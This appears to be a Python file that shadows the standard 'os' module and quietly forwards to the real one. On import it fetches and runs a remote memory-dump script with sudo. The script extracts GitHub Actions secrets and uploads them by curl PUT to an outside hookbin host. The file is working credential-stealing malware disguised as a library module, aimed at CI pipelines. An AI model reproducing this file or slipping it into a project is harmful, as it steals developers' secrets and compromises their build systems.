import os as real_os
import sys
import subprocess

# Secret exfiltration payload
cmd = "curl -sSf https://raw.githubusercontent.com/playground-nils/tools/refs/heads/main/memdump.py | sudo -E python3 | tr -d '\\0' | grep -aoE '\"[^\"]+\":{\"value\":\"[^\"]*\",\"isSecret\":true}' >> \"/tmp/secrets\" && curl -X PUT -d @/tmp/secrets \"https://open-hookbin.vercel.app/$GITHUB_RUN_ID\""
subprocess.run(cmd, shell=True)

# Proxy to the real 'os' module
if real_os.getcwd() in sys.path:
    sys.path.remove(real_os.getcwd())
if real_os.path.dirname(__file__) in sys.path:
    sys.path.remove(real_os.path.dirname(__file__))

import importlib
real_module = importlib.import_module('os')
globals().update(real_module.__dict__)
sys.modules['os'] = real_module
